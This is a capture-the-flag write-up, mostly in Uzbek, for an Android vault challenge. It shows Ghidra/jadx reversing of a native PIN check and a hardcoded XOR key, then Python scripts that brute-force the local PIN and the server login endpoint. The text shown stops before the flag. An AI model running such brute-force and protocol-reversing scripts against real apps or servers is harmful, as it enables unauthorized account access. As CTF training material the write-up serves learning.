# CryptoVault

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6B21083291B108E6`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: mobile/crypto-vault/README.md
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/mobile/crypto-vault/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

A suspicious Android vault application has been intercepted. It combines Android reversing with a web exploitation component. Analyze the APK and exploit the backend to retrieve the flag.

## Concept

A suspicious Android vault application has been intercepted. It combines Android reversing with a web exploitation component. Analyze the APK and exploit the backend to retrieve the flag.

## Objective

Reproduce the documented solution for CryptoVault and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1.2 PinActivity ni tahlil qilish
- 1.3 Native library ni reverse qilish
- 1.4 PIN ni brute-force qilish
- 2.1 ConnectActivity logikasi

## Tools

burpsuite, python, ghidra, jadx

## Phases

### analysis: 1.2 PinActivity ni tahlil qilish

PinActivity.java ni ochsak, 4 xonali PIN kiritish va native funksiya orqali tekshirishni ko'ramiz: PIN tekshiruvi native .so faylda. a() funksiyasi PIN ni oladi va boolean qaytaradi.

```java
public class PinActivity extends AppCompatActivity {
    public native boolean a(String pin);
    // ...
    if (a(pin)) {
        // PIN to'g'ri → ConnectActivity ga o'tish
    }
}
```

### analysis: 1.3 Native library ni reverse qilish

APK ni unzip qilib, lib/x86_64/libvaultcore.so ni Ghidra da ochamiz. Java_com_ctf_cryptovault_PinActivity_a funksiyasini topsak: [!IMPORTANT] PIN SHA-256 hash sifatida saqlanadi: f7f7b664724bce5c7c5ec139634d8f5557fa1693090c19b400236d4e6cb6779c

```c
static const char _ph[] = "f7f7b664724bce5c7c5ec139634d8f5557fa1693090c19b400236d4e6cb6779c";

jboolean PinActivity_a(JNIEnv *env, jobject, jstring pin) {
    const char *p = env->GetStringUTFChars(pin, 0);
    char hash[65];
    sha256(p, hash);        // PIN ni SHA-256 hash qiladi
    return strcmp(hash, _ph) == 0;  // Hardcoded hash bilan solishtiradi
}
```

### exploitation: 1.4 PIN ni brute-force qilish

Faqat 10,000 ta variant (0000-9999). Python bilan tezda topamiz: Natija: PIN = 7293

```python
import hashlib

target = "f7f7b664724bce5c7c5ec139634d8f5557fa1693090c19b400236d4e6cb6779c"

for i in range(10000):
    pin = f"{i:04d}"
    if hashlib.sha256(pin.encode()).hexdigest() == target:
        print(f"✅ PIN topildi: {pin}")
        break
```

### analysis: 2.1 ConnectActivity logikasi

Bu yerda muhim narsa — ilova serverga HTTP so'rov yuboradi, lekin oddiy HTTP emas!

```java
NetHelper net = new NetHelper(ip, port);
String resp = net.post("b2f5", "{}");  // Handshake endpoint
JSONObject json = new JSONObject(resp);
String ht = json.getString("h");       // Handshake token
```

### analysis: 2.2 XOR Encoding

NetHelper.java ni o'qisak, barcha request va response body larini native funksiya orqali encoding qilishini ko'ramiz: [!IMPORTANT] Barcha HTTP traffic XOR + Base64 bilan himoyalangan. Burp Suite da oddiy JSON ko'rinmaydi — faqat Base64 encoded gibberish!

```java
public class NetHelper {
    public native byte[] b(byte[] data);  // XOR transform

    private String enc(String json) {
        byte[] xored = b(json.getBytes());   // XOR encode
        return Base64.encodeToString(xored, Base64.NO_WRAP);  // → Base64
    }

    private String dec(String data) {
        byte[] raw = Base64.decode(data, Base64.NO_WRAP);  // Base64 decode
        byte[] xored = b(raw);              // XOR decode
        return new String(xored);
    }
}
```

### analysis: 2.3 XOR kalitni topish

Ghidra da Java_com_ctf_cryptovault_NetHelper_b funksiyasini ochsak: XOR key: [0xA7, 0x3F, 0x8B, 0xC2, 0x59, 0xE1, 0x7D, 0x44, 0xF6, 0x18] (10 bytes)

```c
static const unsigned char _xk[] = {
    0xA7, 0x3F, 0x8B, 0xC2, 0x59, 0xE1, 0x7D, 0x44, 0xF6, 0x18
};
// Her byte ni _xk bilan XOR qiladi (kalit takrorlanadi)
```

### analysis: 2.4 Python helper yozish

Endi biz o'zimiz server bilan aloqa qila olamiz:

```python
import base64, json, requests

XK = bytes([0xA7, 0x3F, 0x8B, 0xC2, 0x59, 0xE1, 0x7D, 0x44, 0xF6, 0x18])

def xor_transform(data: bytes) -> bytes:
    return bytes([data[i] ^ XK[i % len(XK)] for i in range(len(data))])

def enc(json_str: str) -> str:
    return base64.b64encode(xor_transform(json_str.encode())).decode()

def dec(b64_str: str) -> str:
    return xor_transform(base64.b64decode(b64_str)).decode()

SERVER = "http://IP:PORT"
```

### analysis: 3.1 LoginActivity tahlili

Login endpoint: POST /d8a3 Request: {"u": "user", "p": ""} (XOR + Base64) Header: X-HT: Muvaffaqiyatli: {"t": "", "r": 1} Xato: {"e": 3}

```java
String body = "{\"u\":\"" + u + "\",\"p\":\"" + p + "\"}";
String resp = net.post("d8a3", body);  // Login endpoint
```

### exploitation: 3.2 Server parolni brute-force

Brute-force:

```python
headers = {"X-HT": HT}

for pin in range(1000, 10000):
    body = json.dumps({"u": "user", "p": str(pin)})
    r = requests.post(f"{SERVER}/d8a3", data=enc(body), headers=headers)
    resp = json.loads(dec(r.text))
    
    if "t" in resp:
        TOKEN = <REDACTED_SECRET>"t"]
        ROLE = resp["r"]
        PASS = str(pin)
        print(f"✅ Server PIN: {pin}")
        print(f"   Token: <REDACTED_SECRET>")
        print(f"   Role ID: {ROLE}")
        break
```

### analysis: 4.1 Dashboard tahlili

Ekranda ko'rsatiladi: Role ID: 1 — bu muhim clue! Demak boshqa role ID lar ham bor.

**Expected:** Welcome, user
Role: User (ID: 1)

### flag_recovery: 4.2 Get Flag tugmasi

"Get Secret" tugmasini bossak: Natija: {"e": "permission denied"} ❌ User token bilan flag olish mumkin emas. Admin token kerak!

```java
String resp = net.post("f1c9", "{}");  // Get flag endpoint
// Authorization: Bearer  header bilan
```

### analysis: 4.3 Change Password tahlili

"Change Password" funksiyasini ko'ramiz: Response da "r": 1 qaytayapti — bu bizning role ID. Qiziq!

```java
String body = "{\"u\":\"" + user + "\",\"op\":\"" + oldP + "\",\"np\":\"" + newP + "\"}";
String resp = net.post("e4b7", body);
// Response: {"s": 1, "r": 1, "t": "new_jwt_token"}
```

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `mobile/crypto-vault/README.md`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/mobile/crypto-vault/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
